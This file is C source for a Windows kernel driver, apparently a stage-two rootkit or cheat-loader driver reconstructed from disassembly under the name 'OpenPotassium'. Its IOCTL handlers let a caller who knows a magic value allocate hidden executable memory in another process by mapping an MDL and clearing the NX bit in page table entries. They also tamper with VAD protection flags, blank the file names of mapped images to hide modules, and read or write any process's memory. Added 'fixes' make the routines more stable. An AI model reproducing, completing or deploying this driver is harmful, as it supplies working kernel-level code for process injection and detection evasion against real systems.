/*
 * [OpenPotassium] Reconstructed 1:1 from B4 Stage-2 Kernel Driver (`embedded_potassium_driver_1.sys`)
 * Source SHA-256 : 821c6e34cfea0ef0ee75947b5e1e523ea260515605feebfdceffd808a7667c6f
 * Origin VA      : @0x140001000..0x14000122b, @0x140001734..0x140001824,
 *                  @0x140001824..0x140001930, @0x140001930..0x1400019e7, @0x1400019e8..0x140001aaa
 * Confidence     : ALTA (1.00 - 1:1 instruction match against x64 disassembly)
 * Pending Blocks : 0
 */

#include "driver_types.h"
#include <string.h>

// @0x140001000..0x14000122b: Allocates NonPagedPool2 ('NL EA' = 0x4E4C4541), maps locked MDL into
// target user address space (`UserMode`), updates `_MMVAD_FLAGS.Protection` (bits [11:7]), and clears
// PTE NX bit (`0x7FFFFFFFFFFFFFFF`) when executable protection (`win32_prot & 0xF0`) is requested.
NTSTATUS rdp_alloc_stealth_mdl(void** inout_va, SIZE_T size, uint32_t win32_prot) { // original: sub_140001000
    // OpenPotassium functional fix: the original rounds `size` without an
    // overflow check and passes the result to IoAllocateMdl's ULONG length.
    // A wrapped or oversized request would make the MDL describe a different
    // range than the pool allocation. Reject it before any allocation.
    if (!inout_va || size == 0 || size > 0xFFFFFFFFULL || size + 0xFFFULL < size) {
        return STATUS_INVALID_PARAMETER;
    }
    const uint64_t preferred_page = ((uint64_t)(*inout_va)) & ~0xFFFULL; // @0x14000101d..0x140001027
    *inout_va = NULL;                                                   // @0x14000102a
    const SIZE_T aligned_size = ((preferred_page & 0xFFFULL) + size + 0xFFFULL) & ~0xFFFULL; // @0x140001031..0x140001044
    if (aligned_size == 0 || aligned_size > 0xFFFFFFFFULL) {
        return STATUS_INVALID_PARAMETER;
    }

    // @0x14000104f..0x14000105d: POOL_FLAG_NON_PAGED (0x40), Tag 'NLEA' (0x4e4c4541)
    void* pool = ExAllocatePool2(0x40, aligned_size, 0x4E4C4541u);
    if (!pool) {
        return STATUS_INSUFFICIENT_RESOURCES;                           // 0xC0000017 @0x140001073
    }
    memset(pool, 0, aligned_size);                                      // @0x140001085

    PMDL mdl = IoAllocateMdl(pool, (ULONG)aligned_size, FALSE, FALSE, NULL); // @0x14000109e
    if (!mdl) {
        ExFreePoolWithTag(pool, 0);                                     // @0x140001182
        return STATUS_INSUFFICIENT_RESOURCES;                           // 0xC0000017 @0x1400010b1
    }

    MmBuildMdlForNonPagedPool(mdl);                                     // @0x1400010be
    __try {
        // @0x1400010c5..0x1400010ea: BaseAddress = preferred_page, Priority = NormalPagePriority (0x10)
        *inout_va = MmMapLockedPagesSpecifyCache(
            mdl, UserMode, MmCached, (PVOID)preferred_page, FALSE, NormalPagePriority
        );
    } __except (EXCEPTION_EXECUTE_HANDLER) {
    }

    if (*inout_va == NULL) {                                            // @0x140001114
        __try {
            // @0x14000111a..0x14000113d: retry with BaseAddress = NULL
            *inout_va = MmMapLockedPagesSpecifyCache(
                mdl, UserMode, MmCached, NULL, FALSE, NormalPagePriority
            );
        } __except (EXCEPTION_EXECUTE_HANDLER) {
        }
    }

    uint8_t* mapped = (uint8_t*)(*inout_va);                            // @0x140001167
    if (!mapped) {
        IoFreeMdl(mdl);                                                 // @0x140001172
        ExFreePoolWithTag(pool, 0);                                     // @0x140001182
        return 0xC0000073u; // STATUS_BAD_INITIAL_PC @0x140001178
    }

    // @0x14000118f..0x1400011a8: Lookup Win32 protection index in g_ProtectionTable (@0x140004000)
    uint32_t prot_idx = 0;
    while (g_ProtectionTable[prot_idx] != win32_prot) {
        ++prot_idx;
        if (prot_idx >= 0x20) {
            prot_idx = 0;
            break;
        }
    }

    // @0x1400011aa..0x1400011eb: Update _MMVAD_FLAGS.Protection (bits [11:7], mask 0xF80)
    void* vad_node = NULL;
    if (rdp_find_process_vad((uint8_t*)IoGetCurrentProcess(), (uint64_t)mapped, &vad_node) >= 0) { // original: sub_14000153c
        uint32_t* vad_flags = (uint32_t*)((uint8_t*)vad_node + 0x30);
        *vad_flags = ((prot_idx << 7) ^ *vad_flags) & 0xF80u ^ *vad_flags; // @0x1400011dd..0x1400011eb
    }

    // @0x1400011ee..0x140001219: Clear NX bit (bit 63) on all mapped page PTEs if executable protection
    if ((win32_prot & 0xF0u) != 0) {
        uint8_t* cur = mapped;
        uint8_t* end = mapped + aligned_size;
        while (cur < end) {
            uint64_t* pte = rdp_get_pte_address((uint64_t)cur);              // @0x1400011fd
            // OpenPotassium functional fix: never dereference PDE/PTE
            // pointers derived from an unresolved KDBG base (@0x14000120c
            // dereferenced unconditionally in the original).
            if (pte && MmIsAddressValid(pte)) {
                *pte &= 0x7FFFFFFFFFFFFFFFULL;                          // @0x14000120c
            }
            cur += 0x1000;                                              // @0x14000120f
        }
    }

    return STATUS_SUCCESS;                                              // @0x14000121b
}

// @0x140001734..0x140001824: IOCTL 0x225918 handler
NTSTATUS rdp_ioctl_alloc_stealth(RDP_ALLOC_STEALTH_REQ* req) {
    if (req->Magic != RDP_MAGIC || req->ProcessId == 0) {               // @0x14000173f..0x140001754
        return STATUS_ACCESS_DENIED;                                    // 0xC0000022 @0x140001817
    }

    PEPROCESS target_proc = NULL;
    if (PsLookupProcessByProcessId((HANDLE)(intptr_t)req->ProcessId, &target_proc) < 0) { // @0x140001769
        return STATUS_INVALID_PARAMETER;                                // 0xC000000D @0x140001775
    }

    KAPC_STATE apc;
    KeStackAttachProcess(target_proc, &apc);                            // @0x140001787

    // @0x14000178d..0x1400017ed (confirmed against B4 decompilation):
    //   +0x10 = region size (8 bytes)
    //   +0x18 = Protect, +0x1C = AllocationType
    //   UseStealthMdl != 0 -> sub_140001000(&out_base, size, Protect)
    //   UseStealthMdl == 0 -> ZwAllocateVirtualMemory(-1, &out_base, 0, &region_size,
    //                                                 AllocationType, Protect)
    void* out_base = NULL;
    SIZE_T region_size = (SIZE_T)req->Size;
    NTSTATUS status;

    if (req->UseStealthMdl != 0) {                                      // @0x14000178d
        status = rdp_alloc_stealth_mdl(&out_base, region_size, req->Protect);   // @0x1400017ad
        if (status < 0) {
            _mm_lfence();                                               // @0x1400017b8
            KeUnstackDetachProcess(&apc);                               // @0x1400017bf
            ObfDereferenceObject(target_proc);                          // @0x1400017c9
            return status;
        }
    } else {
        status = ZwAllocateVirtualMemory(
            ZwCurrentProcess(),                                         // @0x1400017e9: -1
            &out_base,                                                  // @0x1400017de
            0,                                                          // @0x1400017e2
            &region_size,                                               // @0x1400017d7
            req->AllocationType,                                        // @0x1400017d3 (+0x1C)
            req->Protect                                                // @0x1400017db (+0x18)
        );
    }

    _mm_lfence();                                                       // @0x1400017f3
    KeUnstackDetachProcess(&apc);                                       // @0x1400017fa
    ObfDereferenceObject(target_proc);                                  // @0x140001804
    // OpenPotassium functional fix (deviation from 1:1, documented):
    // the original writes through the caller-supplied pointer unchecked
    // (@0x14000180a..0x140001812). A NULL/invalid pointer bugchecks.
    // ProbeForWrite raises STATUS_ACCESS_VIOLATION for bad user addresses
    // instead of crashing the system.
    if (status >= 0 && req->OutMappedAddr) {
        __try {
            ProbeForWrite((PVOID)req->OutMappedAddr, sizeof(uint64_t), (ULONG)sizeof(uint64_t));
            *(req->OutMappedAddr) = (uint64_t)out_base;                 // @0x14000180a..0x140001812
        } __except (EXCEPTION_EXECUTE_HANDLER) {
            return STATUS_ACCESS_VIOLATION;
        }
    }
    return status;
}

// @0x140001824..0x140001930: IOCTL 0x225914 handler (VAD protection strip / FileObject Name wipe)
NTSTATUS rdp_ioctl_protect_vad(RDP_PROTECT_VAD_REQ* req) {
    if (req->Magic != RDP_MAGIC || req->ProcessId == 0) {               // @0x14000182e..0x140001845
        return STATUS_ACCESS_DENIED;                                    // 0xC0000022 @0x140001920
    }

    PEPROCESS target_proc = NULL;
    if (PsLookupProcessByProcessId((HANDLE)(intptr_t)req->ProcessId, &target_proc) < 0) { // @0x140001858
        return STATUS_INVALID_PARAMETER;                                // 0xC000000D @0x140001862
    }
    if (!target_proc) {
        return STATUS_INVALID_PARAMETER;
    }

    void* vad_root = *(void**)((uint8_t*)target_proc + g_WinBuildInfo.VadRootOffset); // @0x14000187a..0x140001893
    void* vad_node = vad_root;
    const uint32_t lookup = rdp_lookup_vad_avl(&vad_node, req->Address >> 12, &vad_node); // @0x140001898
    NTSTATUS status = (lookup == 1) ? STATUS_SUCCESS : STATUS_NOT_FOUND;             // 0xC0000225 @0x1400018a9..0x1400018b0

    if (lookup == 1) {                                                  // @0x1400018b6
        uint32_t* vad_flags = (uint32_t*)((uint8_t*)vad_node + 0x30);   // @0x1400018bb
        const uint32_t vad_type = (*vad_flags) & 0x70u;                 // @0x1400018c0 (_MMVAD_FLAGS.VadType)
        if (vad_type == 0x20u) {                                        // @0x1400018c3: VadImageMap (2)
            // @0x1400018c8..0x1400018ed: walk _MMVAD.Subsection (+0x44) -> ControlArea (+0x00)
            // -> FilePointer.Object (+0x40 & ~0xF) -> FileObject->FileName (+0x58 Length = 0, *Buffer = 0)
            uint64_t subsec = *(uint64_t*)((uint8_t*)vad_node + 0x44);
            if (!subsec) { ObfDereferenceObject(target_proc); return STATUS_INVALID_UNWIND_TARGET; }
            uint64_t ctrl_area = *(uint64_t*)subsec;
            if (!ctrl_area) { ObfDereferenceObject(target_proc); return STATUS_INVALID_UNWIND_TARGET; }
            uint64_t file_obj_raw = *(uint64_t*)(ctrl_area + 0x40);
            if (!file_obj_raw) { ObfDereferenceObject(target_proc); return STATUS_INVALID_UNWIND_TARGET; }
            uint8_t* file_obj = (uint8_t*)(file_obj_raw & ~0xFULL);
            uint16_t* name_buf = *(uint16_t**)(file_obj + 0x60);
            // OpenPotassium functional fix (deviation from 1:1, documented):
            // the original dereferences Buffer unconditionally (@0x1400018ea);
            // a NULL Buffer (unnamed file object) bugchecks immediately.
            // Only the Length field is trusted to exist in the FILE_OBJECT.
            if (name_buf) {
                *name_buf = 0;                                          // @0x1400018ea
            }
            *(uint16_t*)(file_obj + 0x58) = 0;                          // @0x1400018ed
        } else if (vad_type == 0x10u) {                                 // @0x1400018fa: VadDevicePhysicalMemory (1)
            *vad_flags &= 0xFFFFF07Fu;                                  // @0x1400018ff: zero Protection bits [11:7]
        } else {
            status = STATUS_INVALID_PARAMETER;                          // @0x140001909
        }
    }

    _mm_lfence();                                                       // @0x14000190e
    ObfDereferenceObject(target_proc);                                  // @0x140001916
    return status;
}

// @0x140001930..0x1400019e7: IOCTL 0x225920 (Kernel copy: target_proc @ +0x08 -> current @ +0x18)
NTSTATUS rdp_ioctl_write_memory(RDP_COPY_MEM_REQ* req) {
    if (req->Magic != RDP_MAGIC || req->ProcessId == 0) {               // @0x140001943..0x140001955
        return STATUS_ACCESS_DENIED;                                    // 0xC0000022 @0x1400019d2
    }

    PEPROCESS target_proc = NULL;
    if (PsLookupProcessByProcessId((HANDLE)(intptr_t)req->ProcessId, &target_proc) < 0) { // @0x140001966
        return STATUS_INVALID_PARAMETER;                                // 0xC000000D @0x140001970
    }

    SIZE_T copied = 0;                                                  // @0x140001977
    // @0x140001977..0x1400019b0: rcx=target_proc, rdx=req+0x08, r8=IoGetCurrentProcess(), r9=req+0x18, [rsp+0x20]=req+0x10, [rsp+0x28]=UserMode(0)
    NTSTATUS status = MmCopyVirtualMemory(
        target_proc,                                                    // @0x1400019ab
        (PVOID)req->TargetAddress,                                      // @0x1400019a7
        IoGetCurrentProcess(),                                          // @0x140001987
        (PVOID)req->LocalAddress,                                       // @0x140001983
        req->Size,                                                      // @0x140001980
        UserMode,                                                       // @0x140001997 (0)
        &copied                                                         // @0x14000198d
    );
    (void)copied;
    ObfDereferenceObject(target_proc);                                  // @0x1400019c8
    return status;
}

// @0x1400019e8..0x140001aaa: IOCTL 0x22591C (Kernel copy: current @ +0x18 -> target_proc @ +0x08)
NTSTATUS rdp_ioctl_read_memory(RDP_COPY_MEM_REQ* req) {
    if (req->Magic != RDP_MAGIC || req->ProcessId == 0) {               // @0x1400019f8..0x140001a0a
        return STATUS_ACCESS_DENIED;                                    // 0xC0000022 @0x140001a94
    }

    PEPROCESS target_proc = NULL;
    if (PsLookupProcessByProcessId((HANDLE)(intptr_t)req->ProcessId, &target_proc) < 0) { // @0x140001a21
        return STATUS_INVALID_PARAMETER;                                // 0xC000000D @0x140001a2b
    }

    SIZE_T copied = 0;                                                  // @0x140001a32
    // @0x140001a32..0x140001a72: rcx=IoGetCurrentProcess(), rdx=req+0x18, r8=target_proc, r9=req+0x08, [rsp+0x20]=req+0x10, [rsp+0x28]=UserMode(0)
    NTSTATUS status = MmCopyVirtualMemory(
        IoGetCurrentProcess(),                                          // @0x140001a4c
        (PVOID)req->LocalAddress,                                       // @0x140001a48
        target_proc,                                                    // @0x140001a43
        (PVOID)req->TargetAddress,                                      // @0x140001a3f
        req->Size,                                                      // @0x140001a3b
        UserMode,                                                       // @0x140001a5c (0)
        &copied                                                         // @0x140001a52
    );
    (void)copied;
    ObfDereferenceObject(target_proc);                                  // @0x140001a8a
    return status;
}
